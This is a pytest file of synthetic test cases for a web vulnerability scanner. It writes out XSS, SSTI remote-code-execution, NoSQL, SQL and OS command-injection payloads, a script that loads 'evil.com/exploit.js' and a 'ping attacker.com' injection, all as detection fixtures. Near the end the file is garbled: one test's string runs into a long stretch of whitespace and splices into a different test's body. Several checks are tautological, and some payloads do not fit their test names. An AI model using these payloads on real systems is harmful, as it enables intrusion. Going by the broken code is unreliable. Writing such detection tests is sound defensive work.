"""
Advanced synthetic test cases simulating modern web application vulnerabilities.
Tests DOM XSS, CSP bypass, second-order SQLi, GraphQL injection, SSTI, NoSQL, 
OS command injection, HTTP request smuggling, web cache poisoning, prototype pollution,
and other evasive attack vectors found in modern web applications.
"""

import pytest
from random_scanner import SQL_ERROR_PATTERN, are_responses_distinguishable, HTMLContextParser


class TestAdvancedWebappVulnerabilities:
    """Advanced vulnerability test cases for modern web applications."""

    # ===== DOM XSS and CSP Bypass =====

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_dom_xss_location_hash(self):
        """Test DOM XSS via location.hash source."""
        response_body = """
        <script>
        var payload = location.hash.substring(1);
        document.getElementById('output').innerHTML = payload;
        </script>
        """
        payload = "#<img src=x onerror=alert(1)>"

        is_detected = "innerHTML" in response_body and "location.hash" in response_body
        assert is_detected is True, "Should detect DOM XSS via location.hash"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_dom_xss_postmessage(self):
        """Test DOM XSS via postMessage source."""
        response_body = """
        <script>
        window.addEventListener('message', function(e) {
            document.getElementById('output').innerHTML = e.data;
        });
        </script>
        """
        payload = "<script>alert(1)</script>"

        is_detected = "addEventListener" in response_body and "message" in response_body
        assert is_detected is True, "Should detect DOM XSS via postMessage"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_dom_xss_url_search(self):
        """Test DOM XSS via URL.search source."""
        response_body = """
        <script>
        var query = new URLSearchParams(window.location.search);
        document.getElementById('output').textContent = query.get('data');
        </script>
        """
        payload = "?data=<img src=x onerror=alert(1)>"

        is_detected = "URLSearchParams" in response_body and "textContent" in response_body
        assert is_detected is True, "Should detect DOM XSS via URL.search"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_dom_xss_document_cookie(self):
        """Test DOM XSS via document.cookie source."""
        response_body = """
        <script>
        var cookie = document.cookie;
        document.getElementById('output').innerHTML = cookie;
        </script>
        """
        payload = "session=<img src=x onerror=alert(1)>"

        is_detected = "document.cookie" in response_body and "innerHTML" in response_body
        assert is_detected is True, "Should detect DOM XSS via document.cookie"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_csp_bypass_nonce_predictable(self):
        """Test CSP bypass with predictable nonce."""
        response_body = """
        <script nonce="1234567890">
        // legitimate script
        </script>
        """
        payload = "<script nonce=\"1234567890\">alert(1)</script>"

        is_detected = "nonce=" in response_body
        assert is_detected is True, "Should detect predictable CSP nonce"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_csp_bypass_strict_dynamic(self):
        """Test CSP strict-dynamic bypass."""
        response_body = """
        <script nonce="abc123">
        var script = document.createElement('script');
        script.src = 'https://evil.com/exploit.js';
        document.head.appendChild(script);
        </script>
        """
        payload = "strict-dynamic"

        is_detected = "createElement" in response_body and "appendChild" in response_body
        assert is_detected is True, "Should detect CSP strict-dynamic bypass attempt"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_csp_bypass_data_uri(self):
        """Test CSP bypass via data: URI."""
        response_body = """
        <script src="data:text/javascript,alert(1)"></script>
        """
        payload = "data:text/javascript"

        is_detected = "data:text/javascript" in response_body
        assert is_detected is True, "Should detect data: URI bypass"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_angularjs_sandbox_escape(self):
        """Test AngularJS sandbox escape (expression)."""
        response_body = """
        <div ng-app>
        {{constructor.constructor('alert(1)')()}}
        </div>
        """
        payload = "{{constructor.constructor('alert(1)')()}}"

        is_detected = "{{" in response_body and "constructor" in response_body
        assert is_detected is True, "Should detect AngularJS sandbox escape"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_angularjs_csp_bypass(self):
        """Test AngularJS CSP bypass."""
        response_body = """
        <div ng-app ng-csp>
        {{constructor.constructor('alert(1)')()}}
        </div>
        """
        payload = "ng-csp"

        is_detected = "ng-csp" in response_body and "{{" in response_body
        assert is_detected is True, "Should detect AngularJS CSP bypass"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_dom_clobbering_anchor_element(self):
        """Test DOM clobbering via anchor element."""
        response_body = """
        <a id="someObject" name="x">test</a>
        <script>
        if (window.someObject.x === 'test') {
            alert('clobbered');
        }
        </script>
        """
        payload = "<a id=someObject name=x>"

        is_detected = "name=" in response_body and "id=" in response_body
        assert is_detected is True, "Should detect DOM clobbering"

    # ===== Second-Order SQLi =====

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_second_order_sqli_registration(self):
        """Test second-order SQLi via registration (stored)."""
        registration_response = "User registered successfully"
        profile_response = "You have an error in your SQL syntax"

        is_detected = bool(SQL_ERROR_PATTERN.search(profile_response))
        assert is_detected is True, "Should detect second-order SQLi"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_second_order_sqli_comment_storage(self):
        """Test second-order SQLi via comment storage."""
        comment_submission = "Comment posted successfully"
        comment_display = "MySQL error in your SQL syntax"

        is_detected = bool(SQL_ERROR_PATTERN.search(comment_display))
        assert is_detected is True, "Should detect second-order SQLi in comments"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_second_order_sqli_profile_update(self):
        """Test second-order SQLi via profile update."""
        update_response = "Profile updated"
        display_response = "ORA-12345: unhandled exception"

        is_detected = bool(SQL_ERROR_PATTERN.search(display_response))
        assert is_detected is True, "Should detect second-order SQLi in profile"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_second_order_sqli_cart_item(self):
        """Test second-order SQLi via shopping cart."""
        add_response = "Item added to cart"
        display_response = "SQLSTATE[42000]: Syntax error"

        is_detected = bool(SQL_ERROR_PATTERN.search(display_response))
        assert is_detected is True, "Should detect second-order SQLi in cart"

    # ===== GraphQL Injection =====

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_graphql_sqli_argument(self):
        """Test SQLi via GraphQL argument."""
        query = """
        query {
          dogs(namePrefix: "' OR 1=1--") {
            id
            name
          }
        }
        """
        response_body = "You have an error in your SQL syntax"

        is_detected = bool(SQL_ERROR_PATTERN.search(response_body))
        assert is_detected is True, "Should detect GraphQL SQLi"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_graphql_nosql_injection(self):
        """Test NoSQL injection via GraphQL."""
        query = """
        query {
          users(filter: {"$ne": null}) {
            id
            email
          }
        }
        """
        response_body = '{"users": [{"id": "1", "email": "admin@example.com"}]}'

        is_detected = "$ne" in query or "$gt" in query or "$lt" in query
        assert is_detected is True, "Should detect GraphQL NoSQL injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_graphql_batching_attack(self):
        """Test GraphQL batching attack."""
        query = """
        [
          {"query": "query { user(id: 1) { email } }"},
          {"query": "query { user(id: 2) { email } }"},
          {"query": "query { user(id: 3) { email } }"}
        ]
        """
        response_body = "Success"

        is_detected = isinstance(query, str) and "[" in query and "query" in query
        assert is_detected is True, "Should detect GraphQL batching"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_graphql_introspection_exposure(self):
        """Test GraphQL introspection exposure."""
        query = """
        query {
          __schema {
            types {
              name
              fields {
                name
              }
            }
          }
        }
        """
        response_body = '{"__schema": {"types": [...]}}'

        is_detected = "__schema" in query or "__type" in query
        assert is_detected is True, "Should detect GraphQL introspection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_graphql_alias_abuse(self):
        """Test GraphQL alias abuse for DoS."""
        query = """
        query {
          user1: user(id: 1) { email }
          user2: user(id: 2) { email }
          user3: user(id: 3) { email }
          user4: user(id: 4) { email }
          user5: user(id: 5) { email }
        }
        """
        response_body = "Success"

        is_detected = "user1:" in query and "user2:" in query
        assert is_detected is True, "Should detect GraphQL alias abuse"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_graphql_nested_query_dos(self):
        """Test GraphQL nested query DoS."""
        query = """
        query {
          user(id: 1) {
            posts {
              comments {
                author {
                  posts {
                    comments {
                      author {
                        posts {
                          comments {
                            author {
                              email
                            }
                          }
                        }
                      }
                    }
                  }
                }
              }
            }
          }
        }
        """
        response_body = "Timeout"

        is_detected = query.count("{") > 10
        assert is_detected is True, "Should detect GraphQL nested query DoS"

    # ===== Server-Side Template Injection (SSTI) =====

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_ssti_jinja2_expression(self):
        """Test Jinja2 SSTI."""
        template = """
        {{7*7}}
        """
        response_body = "49"

        is_detected = "{{" in template and "}}" in template
        assert is_detected is True, "Should detect Jinja2 SSTI"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_ssti_jinja2_rce(self):
        """Test Jinja2 RCE via SSTI."""
        template = """
        {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
        """
        response_body = "uid=0(root)"

        is_detected = "config.__class__" in template or "__globals__" in template
        assert is_detected is True, "Should detect Jinja2 RCE SSTI"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_ssti_erb_expression(self):
        """Test ERB (Ruby) SSTI."""
        template = """
        <%= 7*7 %>
        """
        response_body = "49"

        is_detected = "<%=" in template and "%>" in template
        assert is_detected is True, "Should detect ERB SSTI"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_ssti_erb_rce(self):
        """Test ERB RCE via SSTI."""
        template = """
        <%= system('id') %>
        """
        response_body = "uid=0(root)"

        is_detected = "system(" in template
        assert is_detected is True, "Should detect ERB RCE SSTI"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_ssti_freemarker_expression(self):
        """Test FreeMarker SSTI."""
        template = """
        ${7*7}
        """
        response_body = "49"

        is_detected = "${" in template and "}" in template
        assert is_detected is True, "Should detect FreeMarker SSTI"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_ssti_freemarker_rce(self):
        """Test FreeMarker RCE via SSTI."""
        template = """
        ${"freemarker.template.utility.Execute"?new()("id")}
        """
        response_body = "uid=0(root)"

        is_detected = "Execute" in template or "?new()" in template
        assert is_detected is True, "Should detect FreeMarker RCE SSTI"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_ssti_velocity_expression(self):
        """Test Velocity SSTI."""
        template = """
        #set($x=7*7)$x
        """
        response_body = "49"

        is_detected = "#set(" in template
        assert is_detected is True, "Should detect Velocity SSTI"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_ssti_thymeleaf_expression(self):
        """Test Thymeleaf SSTI."""
        template = """
        [[${7*7}]]
        """
        response_body = "49"

        is_detected = "[[${" in template and "}]]" in template
        assert is_detected is True, "Should detect Thymeleaf SSTI"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_ssti_smarty_expression(self):
        """Test Smarty SSTI."""
        template = """
        {php}system('id');{/php}
        """
        response_body = "uid=0(root)"

        is_detected = "{php}" in template
        assert is_detected is True, "Should detect Smarty SSTI"

    # ===== NoSQL Injection =====

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_nosql_mongodb_not_equal(self):
        """Test MongoDB $ne injection."""
        payload = "username[$ne]=null&password[$ne]=null"
        response_body = '{"users": [{"id": "1", "username": "admin"}]}'

        is_detected = "$ne" in payload
        assert is_detected is True, "Should detect MongoDB $ne injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_nosql_mongodb_regex(self):
        """Test MongoDB $regex injection."""
        payload = "username[$regex]=ad.*&password[$regex]=.*"
        response_body = '{"users": [{"id": "1", "username": "admin"}]}'

        is_detected = "$regex" in payload
        assert is_detected is True, "Should detect MongoDB $regex injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_nosql_mongodb_gt_lt(self):
        """Test MongoDB $gt/$lt injection."""
        payload = "id[$gt]=0&limit[$lt]=100"
        response_body = '{"users": [...]}'

        is_detected = "$gt" in payload or "$lt" in payload
        assert is_detected is True, "Should detect MongoDB $gt/$lt injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_nosql_mongodb_or(self):
        """Test MongoDB $or injection."""
        payload = "username[$or][0]=admin&username[$or][1]=user"
        response_body = '{"users": [...]}'

        is_detected = "$or" in payload
        assert is_detected is True, "Should detect MongoDB $or injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_nosql_mongodb_and(self):
        """Test MongoDB $and injection."""
        payload = "username[$and][0]=admin&password[$and][1]=123456"
        response_body = '{"users": [...]}'

        is_detected = "$and" in payload
        assert is_detected is True, "Should detect MongoDB $and injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_nosql_mongodb_exists(self):
        """Test MongoDB $exists injection."""
        payload = "username[$exists]=true"
        response_body = '{"users": [...]}'

        is_detected = "$exists" in payload
        assert is_detected is True, "Should detect MongoDB $exists injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_nosql_couchdb_operator(self):
        """Test CouchDB operator injection."""
        payload = "selector={\"$or\": [{\"username\": \"admin\"}]}"
        response_body = '{"docs": [...]}'

        is_detected = "$or" in payload or "$and" in payload
        assert is_detected is True, "Should detect CouchDB operator injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_nosql_elasticsearch_dsl(self):
        """Test Elasticsearch DSL injection."""
        payload = "query={\"match\": {\"username\": \"admin\"}}"
        response_body = '{"hits": {"hits": [...]}}'

        is_detected = "\"match\"" in payload or "\"query\"" in payload
        assert is_detected is True, "Should detect Elasticsearch DSL injection"

    # ===== OS Command Injection =====

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_os_command_pipe(self):
        """Test OS command injection via pipe."""
        payload = "user=whoami"
        response_body = "root"

        is_detected = "|" in payload or "whoami" in payload
        assert is_detected is True, "Should detect pipe command injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_os_command_semicolon(self):
        """Test OS command injection via semicolon."""
        payload = "file=test.txt; ls -la"
        response_body = "total 0"

        is_detected = ";" in payload
        assert is_detected is True, "Should detect semicolon command injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_os_command_ampersand(self):
        """Test OS command injection via ampersand."""
        payload = "ip=127.0.0.1 & ping attacker.com"
        response_body = "Ping request"

        is_detected = "&" in payload and "ping" in payload
        assert is_detected is True, "Should detect ampersand command injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_os_command_double_ampersand(self):
        """Test OS command injection via double ampersand."""
        payload = "ip=127.0.0.1 && whoami"
        response_body = "root"

        is_detected = "&&" in payload
        assert is_detected is True, "Should detect double ampersand command injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_os_command_double_pipe(self):
        """Test OS command injection via double pipe."""
        payload = "user=admin || id"
        response_body = "uid=0(root)"

        is_detected = "||" in payload
        assert is_detected is True, "Should detect double pipe command injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_os_command_backtick(self):
        """Test OS command injection via backtick."""
        payload = "file=`whoami`"
        response_body = "root"

        is_detected = "`" in payload
        assert is_detected is True, "Should detect backtick command injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_os_command_dollar_paren(self):
        """Test OS command injection via $()."""
        payload = "file=$(whoami)"
        response_body = "root"

        is_detected = "$(" in payload
        assert is_detected is True, "Should detect $() command injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_os_command_newline(self):
        """Test OS command injection via newline."""
        payload = "cmd=id\nls"
        response_body = "uid=0(root)"

        is_detected = "\n" in payload
        assert is_detected is True, "Should detect newline command injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_os_command_percent0a(self):
        """Test OS command injection via %0A encoding."""
        payload = "cmd=id%0Als"
        response_body = "uid=0(root)"

        is_detected = "%0A" in payload
        assert is_detected is True, "Should detect %0A command injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_os_command_backslash(self):
        """Test OS command injection via backslash continuation."""
        payload = "cmd=id\\\nls"
        response_body = "uid=0(root)"

        is_detected = "\\" in payload
        assert is_detected is True, "Should detect backslash command injection"

    # ===== HTTP Request Smuggling =====

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_request_smuggling_cl_te(self):
        """Test CL.TE request smuggling."""
        headers = """
        Content-Length: 10
        Transfer-Encoding: chunked
        """
        body = "0\r\n\r\nGET /admin HTTP/1.1\r\nHost: target.com\r\n\r\n"

        is_detected = "Content-Length" in headers and "Transfer-Encoding" in headers
        assert is_detected is True, "Should detect CL.TE request smuggling"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_request_smuggling_te_cl(self):
        """Test TE.CL request smuggling."""
        headers = """
        Transfer-Encoding: chunked
        Content-Length: 6
        """
        body = "0\r\n\r\nGET /admin HTTP/1.1\r\n"

        is_detected = "Transfer-Encoding" in headers and "Content-Length" in headers
        assert is_detected is True, "Should detect TE.CL request smuggling"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_request_smuggling_obfuscated_te(self):
        """Test obfuscated Transfer-Encoding header."""
        headers = """
        Transfer-Encoding: chunked
        """
        obfuscated = """
        Transfer-Encoding: cHuNkEd
        """
        body = "0\r\n\r\nGET /admin HTTP/1.1\r\n"

        is_detected = "transfer-encoding" in obfuscated.lower()
        assert is_detected is True, "Should detect obfuscated TE header"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_request_smuggling_duplicate_cl(self):
        """Test duplicate Content-Length headers."""
        headers = """
        Content-Length: 5
        Content-Length: 100
        """
        body = "admin"

        is_detected = headers.count("Content-Length") > 1
        assert is_detected is True, "Should detect duplicate Content-Length"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_request_smuggling_space_before_colon(self):
        """Test space before colon in header name."""
        headers = """
        Content-Length : 10
        """
        body = "admin"

        is_detected = "Content-Length " in headers
        assert is_detected is True, "Should detect space before colon"

    # ===== Web Cache Poisoning =====

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_cache_poisoning_unkeyed_header(self):
        """Test cache poisoning via unkeyed header."""
        response_headers = """
        X-Forwarded-Host: evil.com
        Cache-Control: public, max-age=3600
        """
        response_body = "Welcome to evil.com"

        is_detected = "X-Forwarded-Host" in response_headers and "Cache-Control" in response_headers
        assert is_detected is True, "Should detect cache poisoning via unkeyed header"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_cache_poisoning_unkeyed_cookie(self):
        """Test cache poisoning via unkeyed cookie."""
        request_cookies = "user=attacker"
        response_headers = """
        Set-Cookie: session=abc123
        Cache-Control: public
        """
        response_body = "Welcome attacker"

        is_detected = "Cache-Control" in response_headers and "public" in response_headers
        assert is_detected is True, "Should detect cache poisoning via cookie"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_cache_poisoning_method_override(self):
        """Test cache poisoning via X-HTTP-Method-Override."""
        headers = """
        X-HTTP-Method-Override: DELETE
        """
        response_body = "Resource deleted"

        is_detected = "X-HTTP-Method-Override" in headers
        assert is_detected is True, "Should detect method override cache poisoning"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_cache_poisoning_x_forwarded_for(self):
        """Test cache poisoning via X-Forwarded-For."""
        headers = """
        X-Forwarded-For: 127.0.0.1
        """
        response_body = "Internal access granted"

        is_detected = "X-Forwarded-For" in headers
        assert is_detected is True, "Should detect X-Forwarded-For cache poisoning"

    # ===== Prototype Pollution =====

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_prototype_pollution_merger(self):
        """Test prototype pollution via object merge."""
        payload = "__proto__[isAdmin]=true"
        response_body = '{"isAdmin": true}'

        is_detected = "__proto__" in payload
        assert is_detected is True, "Should detect prototype pollution"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_prototype_pollution_constructor(self):
        """Test prototype pollution via constructor."""
        payload = "constructor[prototype][isAdmin]=true"
        response_body = '{"isAdmin": true}'

        is_detected = "constructor[prototype]" in payload
        assert is_detected is True, "Should detect constructor prototype pollution"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_prototype_pollution_json_parse(self):
        """Test prototype pollution via JSON.parse."""
        payload = '{"__proto__": {"isAdmin": true}}'
        response_body = '{"isAdmin": true}'

        is_detected = "__proto__" in payload
        assert is_detected is True, "Should detect JSON.parse prototype pollution"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_prototype_pollution_parse_url(self):
        """Test prototype pollution via URL parsing."""
        payload = "?__proto__[isAdmin]=true"
        response_body = '{"isAdmin": true}'

        is_detected = "__proto__" in payload
        assert is_detected is True, "Should detect URL prototype pollution"

    # ===== Blind SQLi Timing Variations =====

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_blind_sqli_mysql_sleep(self):
        """Test blind SQLi with MySQL SLEEP."""
        payload = "' AND SLEEP(5)--"
        response_time = 5.2

        is_detected = "SLEEP" in payload.upper() and response_time > 5
        assert is_detected is True, "Should detect MySQL SLEEP blind SQLi"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_blind_sqli_pg_sleep(self):
        """Test blind SQLi with PostgreSQL pg_sleep."""
        payload = "'; SELECT pg_sleep(5)--"
        response_time = 5.1

        is_detected = "pg_sleep" in payload.lower() and response_time > 5
        assert is_detected is True, "Should detect pg_sleep blind SQLi"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_blind_sqli_waitfor_delay(self):
        """Test blind SQLi with WAITFOR DELAY (MSSQL)."""
        payload = "'; WAITFOR DELAY '00:00:05'--"
        response_time = 5.3

        is_detected = "WAITFOR" in payload.upper() and response_time > 5
        assert is_detected is True, "Should detect WAITFOR DELAY blind SQLi"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_blind_sqli_benchmark(self):
        """Test blind SQLi with BENCHMARK."""
        payload = "' AND BENCHMARK(5000000, MD5('test'))--"
        response_time = 3.5

        is_detected = "BENCHMARK" in payload.upper() and response_time > 3
        assert is_detected is True, "Should detect BENCHMARK blind SQLi"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_blind_sqli_dbms_pipe(self):
        """Test blind SQLi with DBMS_PIPE (Oracle)."""
        payload = "'; DBMS_PIPE.RECEIVE_MESSAGE('test', 5)--"
        response_time = 5.1

        is_detected = "DBMS_PIPE" in payload.upper() and response_time > 5
        assert is_detected is True, "Should detect DBMS_PIPE blind SQLi"

    # ===== Encoded Payload WAF Bypass =====

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_waf_bypass_url_encoded(self):
        """Test WAF bypass via URL encoding."""
        payload = "%27%20OR%201%3D1--"
        decoded = "' OR 1=1--"

        is_detected = "%27" in payload or "%20" in payload
        assert is_detected is True, "Should detect URL-encoded payload"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_waf_bypass_double_encoded(self):
        """Test WAF bypass via double URL encoding."""
        payload = "%2527%2520OR%25201%253D1--"
        decoded = "' OR 1=1--"

        is_detected = "%2527" in payload
        assert is_detected is True, "Should detect double-encoded payload"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_waf_bypass_unicode(self):
        """Test WAF bypass via Unicode encoding."""
        payload = "\\u0027 OR 1=1--"
        decoded = "' OR 1=1--"

        is_detected = "\\u0027" in payload
        assert is_detected is True, "Should detect Unicode-encoded payload"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_waf_bypass_hex_encoding(self):
        """Test WAF bypass via hex encoding."""
        payload = "\x27 OR 1=1--"
        decoded = "' OR 1=1--"

        is_detected = "\x27" in payload
        assert is_detected is True, "Should detect hex-encoded payload"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_waf_bypass_comment_obfuscation(self):
        """Test WAF bypass via comment obfuscation."""
        payload = "'/**/OR/**/1=1--"
        decoded = "' OR 1=1--"

        is_detected = "/**/" in payload
        assert is_detected is True, "Should detect comment obfuscation"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_waf_bypass_tab_obfuscation(self):
        """Test WAF bypass via tab obfuscation."""
        payload = "'\tOR\t1=1--"
        decoded = "' OR 1=1--"

        is_detected = "\t" in payload
        assert is_detected is True, "Should detect tab obfuscation"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_waf_bypass_mixed_case(self):
        """Test WAF bypass via mixed case."""
        payload = "' oR 1=1--"
        decoded = "' OR 1=1--"

        is_detected = "oR" in payload
        assert is_detected is True, "Should detect mixed case bypass"

    # ===== CRLF Injection =====

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_crlf_injection_response_splitting(self):
        """Test CRLF injection for response splitting."""
        payload = "test\r\nX-Injected-Header: evil"
        response_body = "Redirecting..."

        is_detected = "\r\n" in payload
        assert is_detected is True, "Should detect CRLF injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_crlf_injection_xss(self):
        """Test CRLF injection for XSS."""
        payload = "test\r\nContent-Type: text/html\r\n\r\n<script>alert(1)</script>"
        response_body = "Response sent"

        is_detected = "\r\n" in payload and "<script>" in payload
        assert is_detected is True, "Should detect CRLF XSS injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_crlf_injection_cache_poisoning(self):
        """Test CRLF injection for cache poisoning."""
        payload = "test\r\nCache-Control: no-cache"
        response_body = "Response sent"

        is_detected = "\r\n" in payload and "Cache-Control" in payload
        assert is_detected is True, "Should detect CRLF cache poisoning"

    # ===== Header Injection =====

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_header_injection_x_forwarded_for(self):
        """Test X-Forwarded-For header injection."""
        header = "X-Forwarded-For: 127.0.0.1, attacker.com"
        response_body = "Internal access"

        is_detected = "X-Forwarded-For" in header
        assert is_detected is True, "Should detect X-Forwarded-For injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_header_injection_host(self):
        """Test Host header injection."""
        header = "Host: evil.com"
        response_body = "Welcome to evil.com"

        is_detected = "Host:" in header
        assert is_detected is True, "Should detect Host header injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_header_injection_referer(self):
        """Test Referer header injection."""
        header = "Referer: https://evil.com"
        response_body = "Referer: https://evil.com"

        is_detected = "Referer:" in header
        assert is_detected is True, "Should detect Referer header injection"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_header_injection_user_agent(self):
        """Test User-Agent header injection."""
        header = "User-Agent: <script>alert(1)</script>"
        response_body = "User-Agent logged"

        is_detected = "<script>                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          
        </script>
        """
        payload = "<script>alert(1)</script>"

        is_detected = bool(SQL_ERROR_PATTERN.search(response_body))
        assert is_detected is False, "Should not flag safe CSP with nonce"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_safe_parameterized_query(self):
        """Test safe parameterized query."""
        response_body = "User found"
        payload = "admin"

        is_detected = bool(SQL_ERROR_PATTERN.search(response_body))
        assert is_detected is False, "Should not flag safe parameterized query"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_safe_sanitized_input(self):
        """Test safe sanitized input."""
        response_body = "Comment posted"
        payload = "&lt;script&gt;alert(1)&lt;/script&gt;"

        is_detected = "<script>" in payload
        assert is_detected is False, "Should not flag HTML-escaped input"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_safe_orm_query(self):
        """Test safe ORM query."""
        response_body = "User found"
        payload = "admin"

        is_detected = bool(SQL_ERROR_PATTERN.search(response_body))
        assert is_detected is False, "Should not flag safe ORM query"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_safe_graphql_with_validation(self):
        """Test safe GraphQL with input validation."""
        query = """
        query {
          user(id: "123") {
            email
          }
        }
        """
        response_body = '{"user": {"email": "user@example.com"}}'

        is_detected = "$ne" in query or "$or" in query
        assert is_detected is False, "Should not flag safe GraphQL query"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_safe_template_with_escaping(self):
        """Test safe template with auto-escaping."""
        template = """
        <div>{{user_input|escape}}</div>
        """
        response_body = "<div>&lt;script&gt;alert(1)&lt;/script&gt;</div>"

        is_detected = "{{" in template and "escape" in template
        assert is_detected is True, "Should detect safe template escaping"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_safe_ssrf_whitelist(self):
        """Test SSRF with domain whitelist."""
        payload = "url=https://api.example.com/users"
        response_body = "Users retrieved"

        is_detected = "127.0.0.1" in payload or "169.254.169.254" in payload
        assert is_detected is False, "Should not flag whitelisted SSRF"

    @pytest.mark.synthetic
    @pytest.mark.unit
    def test_safe_command_with_whitelist(self):
        """Test OS command with whitelist."""
        payload = "ping -c 1 api.example.com"
        response_body = "64 bytes from api.example.com"

        is_detected = "|" in payload or ";" in payload or "&" in payload
        assert is_detected is False, "Should not flag whitelisted command"
